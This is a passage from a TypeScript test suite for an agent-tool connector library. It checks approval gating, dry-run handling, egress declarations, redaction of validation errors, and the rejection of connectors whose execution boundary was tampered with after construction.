      'connector salesforce.createContact: policies.evaluators entry 0 must be an evaluator with a string name and an evaluate function (got "tenant-isolation")',
    ],
  ])('refuses %s as policies.evaluators', (_label, evaluators, message) => {
    // #when / #then
    expect(() =>
      createConnectorBase(
        connectorConfig({
          policies: {
            evaluators: evaluators as ConnectorPolicies['evaluators'],
          },
        }),
      ),
    ).toThrow(new TypeError(message));
  });
});

function countingAccessor<T extends object>(
  target: T,
  field: keyof T,
): () => number {
  const value = target[field];
  let reads = 0;
  Object.defineProperty(target, field, {
    configurable: true,
    enumerable: true,
    get() {
      reads += 1;
      return value;
    },
  });
  return () => reads;
}

function connectorConfig(
  overrides: Partial<ConnectorConfig> = {},
): ConnectorConfig {
  return {
    id: 'salesforce.createContact',
    description: 'Create a Salesforce contact',
    execute: async () => ({ ok: true }),
    permissions: { sideEffect: 'write' },
    ...overrides,
  };
}

function countingConfig(
  field: keyof ConnectorConfig,
  overrides: Partial<ConnectorConfig> = {},
): { config: ConnectorConfig; reads: () => number } {
  const config = connectorConfig(overrides);
  return { config, reads: countingAccessor(config, field) };
}

function countingPolicies(
  field: keyof ConnectorPolicies,
  overrides: Partial<ConnectorConfig> = {},
): { config: ConnectorConfig; reads: () => number } {
  const policies: ConnectorPolicies = { ...overrides.policies };
  const reads = countingAccessor(policies, field);
  const config = connectorConfig({ ...overrides, policies });
  return { config, reads };
}

const CONFIG_READ_CASES: Record<
  keyof ConnectorConfig,
  Partial<ConnectorConfig> | null
> = {
  id: {},
  permissions: {},
  inputSchema: { inputSchema: z.unknown() },
  outputSchema: { outputSchema: z.unknown() },
  dryRunExecute: {
    dryRunExecute: async () => ({ ok: true }),
    permissions: { sideEffect: 'write', dryRun: true },
  },
  description: null,
  execute: null,
  policies: null,
};

const POLICY_READ_CASES: Record<
  keyof ConnectorPolicies,
  Partial<ConnectorConfig> | null
> = {
  idempotencyStore: {
    permissions: { sideEffect: 'write', idempotencyKey: true },
    policies: { idempotencyStore: new InMemoryIdempotencyStore() },
  },
  idempotencyKeyMigration: {
    permissions: { sideEffect: 'write', idempotencyKey: true },
    policies: {
      idempotencyStore: new InMemoryIdempotencyStore(),
      idempotencyKeyMigration: 'legacy-writers-drained',
    },
  },
  rateLimitStore: {
    permissions: { sideEffect: 'write', rateLimit: '2/min' },
    policies: { rateLimitStore: new InMemoryRateLimitStore() },
  },
  rateLimitStoreFailure: {
    permissions: { sideEffect: 'write', rateLimit: '2/min' },
    policies: {
      rateLimitStore: new InMemoryRateLimitStore(),
      rateLimitStoreFailure: 'deny',
    },
  },
  networkEgress: {
    policies: { networkEgress: { allowedDomains: ['api.salesforce.com'] } },
  },
  fetch: null,
  credentialHeaders: { policies: { credentialHeaders: ['X-API-Key'] } },
  requireEgressEnforcement: null,
  evaluators: null,
  writePermissions: null,
  audit: null,
};

// Request contexts for rows whose counted member the call path reads only
// under that context.
const READ_CASE_CONTEXTS: Partial<Record<string, () => ToolExecutionContext>> =
  {
    dryRunExecute: () => makeContext({ dryRun: true }),
    idempotencyStore: () => makeContext({ idempotencyKey: 'order-1' }),
    idempotencyKeyMigration: () => makeContext({ idempotencyKey: 'order-1' }),
  };

async function callOnce(tool: Connector, field: string): Promise<void> {
  const context = READ_CASE_CONTEXTS[field]?.() ?? makeContext();
  await run(tool, {}, context).catch(() => undefined);
}

// Members the call path reads live, so a simulation or a migration
// acknowledgement set or withdrawn after construction applies to the next
// call (the acknowledgement: CONNECTORS.md, "Use the right idempotency
// store"; the simulation: packages/breakwater/CHANGELOG.md, 0.14.0).
const LIVE_CALL_READS: ReadonlySet<string> = new Set([
  'dryRunExecute',
  'idempotencyKeyMigration',
]);

const WRITE_PERMISSIONS_READ_CASES: Record<
  keyof WritePermissionsPolicy,
  WritePermissionsPolicy
> = {
  requireApproval: { requireApproval: ['salesforce.*'] },
  destructiveRequiresApproval: { destructiveRequiresApproval: true },
};

describe('caller-supplied member reads', () => {
  // The rule is "the members createConnectorBase hoists into a local before
  // using them more than once". A further hoist needs a fixture in the records
  // above; their keys require classification when the public interfaces grow.
  for (const [field, overrides] of Object.entries(CONFIG_READ_CASES)) {
    if (overrides === null) continue;
    it(`reads config.${field} once at construction and as documented on a call`, async () => {
      const { config, reads } = countingConfig(
        field as keyof ConnectorConfig,
        overrides,
      );
      const tool = createConnectorBase(config);
      expect(reads()).toBe(1);
      await callOnce(tool, field);
      expect(reads()).toBe(LIVE_CALL_READS.has(field) ? 2 : 1);
    });
  }

  for (const [field, overrides] of Object.entries(POLICY_READ_CASES)) {
    if (overrides === null) continue;
    it(`reads policies.${field} once at construction and as documented on a call`, async () => {
      const { config, reads } = countingPolicies(
        field as keyof ConnectorPolicies,
        overrides,
      );
      const tool = createConnectorBase(config);
      expect(reads()).toBe(1);
      await callOnce(tool, field);
      expect(reads()).toBe(LIVE_CALL_READS.has(field) ? 2 : 1);
    });
  }

  for (const [field, fixture] of Object.entries(WRITE_PERMISSIONS_READ_CASES)) {
    it(`reads policies.writePermissions.${field} once through construction and a call`, async () => {
      const writePermissions: WritePermissionsPolicy = { ...fixture };
      const reads = countingAccessor(
        writePermissions,
        field as keyof WritePermissionsPolicy,
      );
      const tool = createConnectorBase(
        connectorConfig({ policies: { writePermissions } }),
      );
      expect(reads()).toBe(1);
      await callOnce(tool, field);
      expect(reads()).toBe(1);
    });
  }

  it('reads invokeConnector toolCallId once for its check and the call identity', async () => {
    // #given
    const { tool } = makeConnector({ permissions: { sideEffect: 'read' } });
    let reads = 0;
    const options: ConnectorInvocationOptions = {
      get toolCallId() {
        reads += 1;
        return 'call-1';
      },
    };

    // #when
    await invokeConnector(tool, input, options);

    // #then
    expect(reads).toBe(1);
  });
});

describe('createConnector classification', () => {
  it('compiles to a working Mastra tool', async () => {
    // #given
    const { tool, execute } = makeConnector();
    // #when / #then
    expect(tool.id).toBe('salesforce.createContact');
    expect(await run(tool, input)).toEqual({ ok: true });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('exposes the frozen manifest via connectorManifest()', () => {
    // #given
    const { tool } = makeConnector({
      permissions: { sideEffect: 'read', egress: ['api.salesforce.com'] },
    });
    // #when
    const manifest = connectorManifest(tool);
    // #then
    expect(manifest).toMatchObject({
      sideEffect: 'read',
      egress: ['api.salesforce.com'],
    });
    expect(Object.isFrozen(manifest)).toBe(true);
    expect(Object.isFrozen(manifest?.egress)).toBe(true);
    expect(connectorManifest({})).toBeUndefined();
  });

  it('compiles truthful MCP annotations from the manifest', () => {
    // #given / #when
    const read = makeConnector({
      permissions: { sideEffect: 'read' },
    }).tool;
    const destructive = makeConnector({
      permissions: {
        sideEffect: 'destructive',
        egress: ['api.salesforce.com'],
        idempotencyKey: true,
      },
      policies: { idempotencyStore: new InMemoryIdempotencyStore() },
    }).tool;
    // #then
    expect(read.mcp?.annotations).toMatchObject({
      readOnlyHint: true,
      destructiveHint: false,
      idempotentHint: false,
      openWorldHint: false,
    });
    expect(destructive.mcp?.annotations).toMatchObject({
      readOnlyHint: false,
      destructiveHint: true,
      idempotentHint: true,
      openWorldHint: true,
    });
  });

  it('compiles approval policy into a Mastra requireApproval predicate', () => {
    // #given — gated connectors compile a per-call predicate (Mastra's
    // CoreToolBuilder turns it into needsApprovalFn, authoritative per
    // call); ungated connectors compile no approval at all
    type ApprovalPredicate = (
      inputData: unknown,
      ctx?: { requestContext?: Record<string, unknown> },
    ) => boolean;
    const destructive = makeConnector({
      permissions: { sideEffect: 'destructive' },
    }).tool.requireApproval as ApprovalPredicate;
    const orgGated = makeConnector({
      permissions: { sideEffect: 'write' },
      policies: { writePermissions: { requireApproval: ['salesforce.*'] } },
    }).tool.requireApproval as ApprovalPredicate;

    // #when / #then — a normal call requires approval; a dry-run request
    // skips the agent pause; a ctx-less evaluation stays fail-closed
    // (Mastra's network/durable paths omit the context)
    for (const predicate of [destructive, orgGated]) {
      expect(typeof predicate).toBe('function');
      expect(predicate(input, { requestContext: {} })).toBe(true);
      expect(
        predicate(input, { requestContext: { [DRY_RUN_CONTEXT_KEY]: true } }),
      ).toBe(false);
      expect(predicate(input)).toBe(true);
      expect(predicate(input, {})).toBe(true);
    }
    // Tool's constructor defaults absent requireApproval to false.
    expect(
      makeConnector({ permissions: { sideEffect: 'read' } }).tool
        .requireApproval,
    ).toBe(false);
  });

  it('rejects URL-shaped egress declarations at definition time', () => {
    // #when / #then
    expect(() =>
      makeConnector({
        permissions: {
          sideEffect: 'read',
          egress: ['https://api.salesforce.com'],
        },
      }),
    ).toThrow(TypeError);
  });
});

describe('invokeConnector options', () => {
  function dryRunConnector() {
    const execute = vi.fn(async () => ({ simulated: false }));
    const dryRunExecute = vi.fn(async () => ({ simulated: true }));
    const tool = createConnector({
      id: 'direct.options',
      description: 'Check the invocation options',
      execute,
      dryRunExecute,
      permissions: { sideEffect: 'write', dryRun: true },
    });
    return { tool, execute, dryRunExecute };
  }

  function dryRunRequest(): RequestContext {
    const requestContext = new RequestContext();
    requestContext.set(DRY_RUN_CONTEXT_KEY, true);
    return requestContext;
  }

  it.each([
    'requestcontext',
    'context',
    'ctx',
    'request_context',
    'runtimeContext',
  ])('refuses the misspelled option %s, which would drop the dry-run request', async (key) => {
    // #given
    const { tool, execute, dryRunExecute } = dryRunConnector();

    // #when / #then
    await expect(
      invokeConnector(tool, {}, {
        [key]: dryRunRequest(),
      } as ConnectorInvocationOptions),
    ).rejects.toMatchObject({
      name: 'ConnectorInvocationError',
      code: 'CONNECTOR_INVOCATION_OPTIONS_INVALID',
      message: `invokeConnector options has unknown field ${JSON.stringify(key)} (valid fields: requestContext, abortSignal, observe, toolCallId)`,
    });
    expect(execute).not.toHaveBeenCalled();
    expect(dryRunExecute).not.toHaveBeenCalled();
  });

  it.each<[string, unknown, string]>([
    ['a string', 'x', '"x"'],
    ['null', null, 'null'],
    ['a list', [], 'an array'],
  ])('refuses %s as the options', async (_label, options, got) => {
    // #given
    const { tool, execute } = dryRunConnector();

    // #when / #then
    await expect(
      invokeConnector(tool, {}, options as ConnectorInvocationOptions),
    ).rejects.toMatchObject({
      code: 'CONNECTOR_INVOCATION_OPTIONS_INVALID',
      message: `invokeConnector options must be an object (got ${got})`,
    });
    expect(execute).not.toHaveBeenCalled();
  });

  it.each<[string, unknown, string]>([
    ['a plain object', { 'breakwater.dryRun': true }, 'object'],
    ['a Map', new Map([['breakwater.dryRun', true]]), 'object'],
    ['a string', 'ctx', '"ctx"'],
  ])('refuses %s as the requestContext', async (_label, requestContext, got) => {
    // #given
    const { tool, execute, dryRunExecute } = dryRunConnector();

    // #when / #then
    await expect(
      invokeConnector(tool, {}, {
        requestContext,
      } as ConnectorInvocationOptions),
    ).rejects.toMatchObject({
      code: 'CONNECTOR_INVOCATION_OPTIONS_INVALID',
      message: `invokeConnector requestContext must be a RequestContext when provided (got ${got})`,
    });
    expect(execute).not.toHaveBeenCalled();
    expect(dryRunExecute).not.toHaveBeenCalled();
  });

  it('still simulates under the correctly spelled requestContext, and runs with no options', async () => {
    // #given
    const { tool, execute, dryRunExecute } = dryRunConnector();

    // #when
    const simulated = await invokeConnector(
      tool,
      {},
      { requestContext: dryRunRequest() },
    );
    const real = await invokeConnector(tool, {});

    // #then
    expect(simulated).toEqual({ simulated: true });
    expect(real).toEqual({ simulated: false });
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
    expect(execute).toHaveBeenCalledTimes(1);
  });
});

describe('invokeConnector', () => {
  it('forwards the supported direct-call context without exposing its private carrier', async () => {
    const requestContext = new RequestContext();
    const abortController = new AbortController();
    const observe = {
      async span<T>(_name: string, fn: () => T | Promise<T>): Promise<T> {
        return fn();
      },
      log: vi.fn(),
    } satisfies ToolExecutionContext['observe'];
    const received = vi.fn();
    const tool = createConnector<{ value: string }, { value: string }>({
      id: 'direct.context',
      description: 'Inspect the supported direct invocation context',
      execute: async (value, context) => {
        received(context);
        expect(Object.getOwnPropertySymbols(context)).toEqual([]);
        return value;
      },
      permissions: { sideEffect: 'read' },
    });

    await expect(
      invokeConnector(
        tool,
        { value: 'ok' },
        {
          requestContext,
          abortSignal: abortController.signal,
          observe,
        },
      ),
    ).resolves.toEqual({ value: 'ok' });
    expect(received).toHaveBeenCalledWith(
      expect.objectContaining({
        requestContext,
        abortSignal: abortController.signal,
        observe,
      }),
    );
  });

  it('supplies Mastra no-op observation when the host omits an observer', async () => {
    const tool = createConnector<{ value: string }, { value: string }>({
      id: 'direct.default-observe',
      description: 'Use the default direct invocation observer',
      execute: async (inputData, context) => {
        context.observe.log('info', 'default observer');
        return context.observe.span('default span', () => inputData);
      },
      permissions: { sideEffect: 'read' },
    });

    await expect(invokeConnector(tool, { value: 'observed' })).resolves.toEqual(
      { value: 'observed' },
    );
  });

  it('does not expose its private carrier to dry-run execution', async () => {
    const requestContext = new RequestContext();
    requestContext.set(DRY_RUN_CONTEXT_KEY, true);
    const dryRunExecute = vi.fn(async (_input, context) => {
      expect(Object.getOwnPropertySymbols(context)).toEqual([]);
      return { simulated: true };
    });
    const tool = createConnector<unknown, { simulated: boolean }>({
      id: 'direct.dry-run',
      description: 'Inspect a direct dry-run context',
      execute: async () => ({ simulated: false }),
      dryRunExecute,
      permissions: { sideEffect: 'write', dryRun: true },
    });

    await expect(
      invokeConnector(tool, {}, { requestContext }),
    ).resolves.toEqual({ simulated: true });
    expect(dryRunExecute).toHaveBeenCalledTimes(1);
  });

  it('matches an exact direct tool-call grant without fabricating an agent context', async () => {
    const execute = vi.fn(async (_input, context: ToolExecutionContext) => {
      expect(context.agent).toBeUndefined();
      expect(Object.getOwnPropertySymbols(context)).toEqual([]);
      return { ok: true };
    });
    const tool = createConnector<{ value: string }, { ok: boolean }>({
      id: 'direct.approved',
      description: 'Exercise a direct tool-call grant',
      execute,
      permissions: { sideEffect: 'write', requiresApproval: true },
    });
    const requestContext = makeToolCallGrantContext({
      connectorId: 'direct.approved',
    }).requestContext;

    await expect(
      invokeConnector(
        tool,
        { value: 'ok' },
        { requestContext, toolCallId: 'call-1' },
      ),
    ).resolves.toEqual({ ok: true });
    await expect(
      invokeConnector(
        tool,
        { value: 'wrong-id' },
        { requestContext, toolCallId: 'call-2' },
      ),
    ).rejects.toMatchObject({
      policy: 'write-permissions',
    });
    await expect(
      invokeConnector(tool, { value: 'omitted-id' }, { requestContext }),
    ).rejects.toMatchObject({
      policy: 'write-permissions',
    });
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('supports suspension and run grants without a tool-call identity', async () => {
    const tool = createConnector<unknown, { ok: boolean }>({
      id: 'direct.broader-grant',
      description: 'Exercise broader direct grant scopes',
      execute: async () => ({ ok: true }),
      permissions: { sideEffect: 'write', requiresApproval: true },
    });
    const suspensionContext = makeContext({
      approved: ['direct.broader-grant'],
    }).requestContext;

    await expect(
      invokeConnector(tool, {}, { requestContext: suspensionContext }),
    ).resolves.toEqual({ ok: true });

    const runContext = new RequestContext();
    runContext.set(WORKFLOW_SCOPE_CONTEXT_KEY, 'workflow-1');
    runContext.set('runId', 'run-1');
    runContext.set(CONNECTOR_EXECUTION_CONTEXT_KEY, {
      kind: 'start',
      workflowId: 'workflow-1',
      runId: 'run-1',
    });
    runContext.set(CONNECTOR_GRANTS_CONTEXT_KEY, [
      {
        scope: 'run',
        connectorId: 'direct.broader-grant',
        workflowId: 'workflow-1',
        runId: 'run-1',
      },
    ]);
    await expect(
      invokeConnector(tool, {}, { requestContext: runContext }),
    ).resolves.toEqual({ ok: true });
  });

  it('isolates concurrent tool-call identities on a shared RequestContext', async () => {
    const tool = createConnector<{ call: string }, { call: string }>({
      id: 'direct.concurrent-grants',
      description: 'Exercise concurrent direct grant identity',
      execute: async ({ call }) => {
        await Promise.resolve();
        return { call };
      },
      permissions: { sideEffect: 'write', requiresApproval: true },
    });
    const requestContext = makeToolCallGrantContext({
      connectorId: 'direct.concurrent-grants',
      grants: ['call-a', 'call-b'].map((toolCallId) => ({
        scope: 'tool-call',
        connectorId: 'direct.concurrent-grants',
        workflowId: 'workflow-1',
        runId: 'tenant_run-1',
        isolationScope: 'tenant',
        suspension: {
          stepPath: ['gate'],
          suspendedAt: 1_000,
          resumeCount: 2,
        },
        toolCallId,
      })),
    }).requestContext;

    await expect(
      Promise.all([
        invokeConnector(
          tool,
          { call: 'a' },
          { requestContext, toolCallId: 'call-a' },
        ),
        invokeConnector(
          tool,
          { call: 'b' },
          { requestContext, toolCallId: 'call-b' },
        ),
      ]),
    ).resolves.toEqual([{ call: 'a' }, { call: 'b' }]);
  });

  it('rejects a malformed direct tool-call identity before execution', async () => {
    const { tool, execute } = makeConnector({
      permissions: { sideEffect: 'read' },
    });

    await expect(
      invokeConnector(tool, input, { toolCallId: '' }),
    ).rejects.toThrow(TypeError);
    await expect(
      invokeConnector(tool, input, {
        toolCallId: 42,
      } as unknown as ConnectorInvocationOptions),
    ).rejects.toThrow(TypeError);
    expect(execute).not.toHaveBeenCalled();
  });

  it('redacts input validation issues and validator exceptions', async () => {
    const issueSecret = 'private-input-issue-12ec2a';
    const issueTool = createConnector<
      { secret: string },
      { accepted: boolean }
    >({
      id: 'direct.input-issue',
      description: 'Reject a private input value',
      inputSchema: z.object({
        secret: z.string().refine(() => false, {
          message: `rejected ${issueSecret}`,
        }),
      }),
      execute: async () => ({ accepted: true }),
      permissions: { sideEffect: 'read' },
    });

    const issue = await invokeConnector(issueTool, {
      secret: issueSecret,
    }).catch((error: unknown) => error);
    expect(issue).toMatchObject({
      name: 'ConnectorValidationError',
      message: 'connector invocation failed validation',
      connector: 'direct.input-issue',
      phase: 'input',
    });
    expect(issue).toBeInstanceOf(ConnectorValidationError);
    expect(exposedErrorText(issue)).not.toContain(issueSecret);
    expect('cause' in (issue as object)).toBe(false);

    const exceptionSecret = 'private-input-exception-b779b3';
    const exceptionTool = createConnector<string, string>({
      id: 'direct.input-exception',
      description: 'Throw from input validation',
      inputSchema: standardStringSchema(() => {
        throw new Error(exceptionSecret);
      }),
      execute: async (value) => value,
      permissions: { sideEffect: 'read' },
    });
    const exception = await invokeConnector(
      exceptionTool,
      exceptionSecret,
    ).catch((error: unknown) => error);
    expect(exception).toMatchObject({
      message: 'connector invocation failed validation',
      connector: 'direct.input-exception',
      phase: 'input',
    });
    expect(exposedErrorText(exception)).not.toContain(exceptionSecret);
    expect('cause' in (exception as object)).toBe(false);
  });

  it('contains a rejecting async input validator without an unhandled rejection', async () => {
    const validatorSecret = 'private-async-input-validator-62ad7e';
    const unhandled: unknown[] = [];
    const onUnhandled = (reason: unknown) => unhandled.push(reason);
    process.on('unhandledRejection', onUnhandled);
    try {
      const tool = createConnector<string, string>({
        id: 'direct.async-input-validator',
        description: 'Contain a rejecting async input validator',
        inputSchema: standardStringSchema(async () => {
          throw new Error(validatorSecret);
        }),
        execute: async (value) => value,
        permissions: { sideEffect: 'read' },
      });

      const failure = await invokeConnector(tool, validatorSecret).catch(
        (error: unknown) => error,
      );
      await new Promise<void>((resolve) => setImmediate(resolve));
      expect(failure).toMatchObject({
        name: 'ConnectorValidationError',
        message: 'connector invocation failed validation',
        connector: 'direct.async-input-validator',
        phase: 'input',
      });
      expect(exposedErrorText(failure)).not.toContain(validatorSecret);
      expect(unhandled).toEqual([]);
    } finally {
      process.off('unhandledRejection', onUnhandled);
    }
  });

  it('preserves non-enumerable Standard Schema properties', async () => {
    const standard = Object.defineProperties(
      {},
      {
        version: { value: 1 },
        vendor: { value: 'breakwater-non-enumerable-test' },
        validate: {
          value: (value: unknown) =>
            typeof value === 'string'
              ? { value }
              : { issues: [{ message: 'expected string' }] },
        },
        jsonSchema: {
          value: {
            input: () => ({ type: 'string' }),
            output: () => ({ type: 'string' }),
          },
        },
      },
    );
    const schema = Object.defineProperty({}, '~standard', {
      configurable: true,
      value: standard,
    }) as PublicSchema<string>;
    const execute = vi.fn(async (value: string) => value);
    const tool = createConnector<string, string>({
      id: 'direct.non-enumerable-standard-schema',
      description: 'Preserve non-enumerable Standard Schema properties',
      inputSchema: schema,
      execute,
      permissions: { sideEffect: 'read' },
    });

    await expect(
      invokeConnector(tool, 42 as unknown as string),
    ).rejects.toMatchObject({
      connector: 'direct.non-enumerable-standard-schema',
      phase: 'input',
    });
    expect(execute).not.toHaveBeenCalled();
  });

  it('redacts output validation issues and exceptions without changing raw execute', async () => {
    const issueSecret = 'private-output-issue-3afc14';
    const issueTool = createConnector<unknown, { secret: string }>({
      id: 'direct.output-issue',
      description: 'Reject a private output value',
      outputSchema: z.object({
        secret: z.string().refine(() => false, {
          message: `rejected ${issueSecret}`,
        }),
      }),
      execute: async () => ({ secret: issueSecret }),
      permissions: { sideEffect: 'read' },
    });
    const issue = await invokeConnector(issueTool, {}).catch(
      (error: unknown) => error,
    );
    expect(issue).toMatchObject({
      message: 'connector invocation failed validation',
      connector: 'direct.output-issue',
      phase: 'output',
    });
    expect(exposedErrorText(issue)).not.toContain(issueSecret);
    expect('cause' in (issue as object)).toBe(false);

    const exceptionSecret = 'private-output-exception-ff4a45';
    const exceptionTool = createConnector<unknown, string>({
      id: 'direct.output-exception',
      description: 'Throw from output validation',
      outputSchema: standardStringSchema(() => {
        throw new Error(exceptionSecret);
      }),
      execute: async () => exceptionSecret,
      permissions: { sideEffect: 'read' },
    });
    await expect(run(exceptionTool, {})).rejects.toThrow(exceptionSecret);
    const exception = await invokeConnector(exceptionTool, {}).catch(
      (error: unknown) => error,
    );
    expect(exception).toMatchObject({
      message: 'connector invocation failed validation',
      connector: 'direct.output-exception',
      phase: 'output',
    });
    expect(exposedErrorText(exception)).not.toContain(exceptionSecret);
    expect('cause' in (exception as object)).toBe(false);
  });

  it('pins a retained backing output validator at construction', async () => {
    const outputSecret = 'private-retained-output-validator-eae2c1';
    const outputSchema = standardStringSchema(() => ({
      issues: [{ message: `rejected ${outputSecret}` }],
    }));
    const execute = vi.fn(async () => outputSecret);
    const tool = createConnector<unknown, string>({
      id: 'direct.retained-output-validator',
      description: 'Pin a retained backing output validator',
      outputSchema,
      execute,
      permissions: { sideEffect: 'read' },
    });
    (
      outputSchema as {
        '~standard': { validate: (value: unknown) => { value: string } };
      }
    )['~standard'].validate = () => ({ value: outputSecret });

    const failure = await invokeConnector(tool, {}).catch(
      (error: unknown) => error,
    );
    expect(failure).toMatchObject({
      name: 'ConnectorValidationError',
      message: 'connector invocation failed validation',
      connector: 'direct.retained-output-validator',
      phase: 'output',
    });
    expect(exposedErrorText(failure)).not.toContain(outputSecret);
    expect(execute).toHaveBeenCalledTimes(1);
  });

  it('returns legitimate validation-shaped application output unchanged', async () => {
    const output = {
      error: true as const,
      message: 'business result',
      validationErrors: { errors: ['application-owned'], fields: {} },
    };
    const tool = createConnector<unknown, typeof output>({
      id: 'direct.validation-shaped-output',
      description:
        'Return an application result shaped like a validation error',
      outputSchema: z.custom<typeof output>(() => true),
      execute: async () => output,
      permissions: { sideEffect: 'read' },
    });

    await expect(invokeConnector(tool, {})).resolves.toBe(output);
  });

  it('does not inspect validation-like properties on successful application output', async () => {
    const readError = vi.fn(() => {
      throw new Error('application getter must not run');
    });
    const output = Object.defineProperty(
      { value: 'application-owned' },
      'error',
      { enumerable: true, get: readError },
    );
    const tool = createConnector<unknown, typeof output>({
      id: 'direct.application-accessor-output',
      description: 'Return output with an application-owned error accessor',
      execute: async () => output,
      permissions: { sideEffect: 'read' },
    });

    await expect(invokeConnector(tool, {})).resolves.toBe(output);
    expect(readError).not.toHaveBeenCalled();
  });

  it('applies input and output schema transformations exactly once', async () => {
    const inputTransform = vi.fn((value: string) => `${value}:input`);
    const outputTransform = vi.fn((value: string) => `${value}:output`);
    const execute = vi.fn(async ({ value }: { value: string }) => value);
    const tool = createConnector<{ value: string }, string>({
      id: 'direct.transform-once',
      description: 'Transform direct input and output once',
      inputSchema: z.object({ value: z.string().transform(inputTransform) }),
      outputSchema: z.string().transform(outputTransform),
      execute,
      permissions: { sideEffect: 'read' },
    });

    await expect(invokeConnector(tool, { value: 'raw' })).resolves.toBe(
      'raw:input:output',
    );
    expect(inputTransform).toHaveBeenCalledTimes(1);
    expect(outputTransform).toHaveBeenCalledTimes(1);
    expect(execute).toHaveBeenCalledWith(
      { value: 'raw:input' },
      expect.any(Object),
      expect.any(Object),
    );
  });

  it('preserves a Zod v3 input schema and applies its transform once', async () => {
    const transform = vi.fn((value: string) => `${value}:zod-v3`);
    const execute = vi.fn(async ({ value }: { value: string }) => value);
    const tool = createConnector<{ value: string }, string>({
      id: 'direct.zod-v3-input',
      description: 'Preserve a non-configurable Zod v3 schema boundary',
      inputSchema: z3.object({ value: z3.string().transform(transform) }),
      execute,
      permissions: { sideEffect: 'read' },
    });

    await expect(invokeConnector(tool, { value: 'raw' })).resolves.toBe(
      'raw:zod-v3',
    );
    expect(transform).toHaveBeenCalledTimes(1);
    expect(execute).toHaveBeenCalledWith(
      { value: 'raw:zod-v3' },
      expect.any(Object),
      expect.any(Object),
    );
  });

  it('preserves schema methods that use private fields', async () => {
    class PrivateFieldSchema {
      readonly #prefix = 'private';
      readonly '~standard' = {
        version: 1 as const,
        vendor: 'breakwater-private-field-test',
        validate: (value: unknown) => ({ value: String(value) }),
        jsonSchema: {
          input: () => ({ type: 'string' }),
          output: () => ({ type: 'string' }),
        },
      };

      parse(value: string): string {
        return `${this.#prefix}:${value}`;
      }
    }
    const schema = new PrivateFieldSchema() as PublicSchema<string> & {
      parse(value: string): string;
    };
    const tool = createConnector<string, string>({
      id: 'direct.private-field-schema',
      description: 'Preserve private-field schema methods',
      inputSchema: schema,
      execute: async (value) => value,
      permissions: { sideEffect: 'read' },
    });

    expect((tool.inputSchema as typeof schema).parse('value')).toBe(
      'private:value',
    );
    await expect(invokeConnector(tool, 'value')).resolves.toBe('value');
  });

  it('forwards Standard Schema validation options on input and raw output', async () => {
    const inputValidate = vi.fn((value: unknown, _options?: unknown) => ({
      value: String(value),
    }));
    const outputValidate = vi.fn((value: unknown, _options?: unknown) => ({
      value: String(value),
    }));
    const tool = createConnector<string, string>({
      id: 'direct.schema-validation-options',
      description: 'Preserve Standard Schema validation options',
      inputSchema: standardStringSchema(inputValidate),
      outputSchema: standardStringSchema(outputValidate),
      execute: async (value) => value,
      permissions: { sideEffect: 'read' },
    });
    const options = { libraryOptions: { mode: 'strict' } };
    const inputSchema = tool.inputSchema as unknown as {
      '~standard': {
        validate(value: unknown, options?: unknown): unknown;
      };
    };
    const outputSchema = tool.outputSchema as unknown as {
      '~standard': {
        validate(value: unknown, options?: unknown): unknown;
      };
    };

    inputSchema['~standard'].validate('input', options);
    outputSchema['~standard'].validate('output', options);

    expect(inputValidate).toHaveBeenCalledWith('input', options);
    expect(outputValidate).toHaveBeenCalledWith('output', options);
  });

  it('rejects plain tools and modified connector execution surfaces', async () => {
    const plain = createTool({
      id: 'plain-tool',
      description: 'Not a Breakwater connector',
      execute: async () => ({ ok: true }),
    });
    await expect(
      invokeConnector(
        plain as unknown as Connector<unknown, { ok: boolean }>,
        {},
      ),
    ).rejects.toThrow(
      'invokeConnector requires a connector created by createConnector()',
    );
    const original = createConnector<unknown, { ok: boolean }>({
      id: 'direct.original',
      description: 'Original connector for a copied lookalike',
      execute: async () => ({ ok: true }),
      permissions: { sideEffect: 'read' },
    });
    const copied = { ...original } as Connector<unknown, { ok: boolean }>;
    await expect(invokeConnector(copied, {})).rejects.toThrow(
      'invokeConnector requires a connector created by createConnector()',
    );

    const mutations = [
      (tool: Connector<{ value: string }, { ok: boolean }>) => {
        tool.id = 'modified-id';
      },
      (tool: Connector<{ value: string }, { ok: boolean }>) => {
        tool.execute = async () => ({ ok: false });
      },
      (tool: Connector<{ value: string }, { ok: boolean }>) => {
        tool.inputSchema = undefined;
      },
      (tool: Connector<{ value: string }, { ok: boolean }>) => {
        tool.outputSchema = undefined;
      },
    ];
    for (const mutate of mutations) {
      const execute = vi.fn(async () => ({ ok: true }));
      const tool = createConnector<{ value: string }, { ok: boolean }>({
        id: 'direct.immutable-boundary',
        description: 'Pin the direct invocation boundary',
        inputSchema: z.object({ value: z.string() }),
        outputSchema: z.object({ ok: z.boolean() }),
        execute,
        permissions: { sideEffect: 'read' },
      });
      mutate(tool);
      await expect(invokeConnector(tool, { value: 'ok' })).rejects.toThrow(
        'invokeConnector refuses a connector whose execution boundary was modified after construction',
      );
      expect(execute).not.toHaveBeenCalled();
    }
  });

  it('rejects in-place mutation of Standard Schema validators', async () => {
    const mutateValidator = (
      schema: unknown,
      validate: (value: unknown) => { value: unknown },
    ) => {
      const standard = (
        schema as {
          '~standard': { validate: (value: unknown) => { value: unknown } };
        }
      )['~standard'];
      standard.validate = validate;
    };

    const inputExecute = vi.fn(async () => ({ ok: true }));
    const inputTool = createConnector<{ value: string }, { ok: boolean }>({
      id: 'direct.mutated-input-validator',
      description: 'Reject an in-place input validator mutation',
      inputSchema: z.object({ value: z.string() }),
      execute: inputExecute,
      permissions: { sideEffect: 'read' },
    });
    mutateValidator(inputTool.inputSchema, () => ({
      value: { value: 'bypassed' },
    }));
    await expect(
      invokeConnector(inputTool, { value: 'untrusted' }),
    ).rejects.toThrow(
      'invokeConnector refuses a connector whose execution boundary was modified after construction',
    );
    expect(inputExecute).not.toHaveBeenCalled();

    const outputExecute = vi.fn(async () => ({ ok: true }));
    const outputTool = createConnector<unknown, { ok: boolean }>({
      id: 'direct.mutated-output-validator',
      description: 'Reject an in-place output validator mutation',
      outputSchema: z.object({ ok: z.boolean() }),
      execute: outputExecute,
      permissions: { sideEffect: 'read' },
    });
    mutateValidator(outputTool.outputSchema, () => ({
      value: { ok: false },
    }));
    await expect(invokeConnector(outputTool, {})).rejects.toThrow(
      'invokeConnector refuses a connector whose execution boundary was modified after construction',
    );
    expect(outputExecute).not.toHaveBeenCalled();
  });

  it('rejects in-place mutation of a callable Standard Schema validator', async () => {
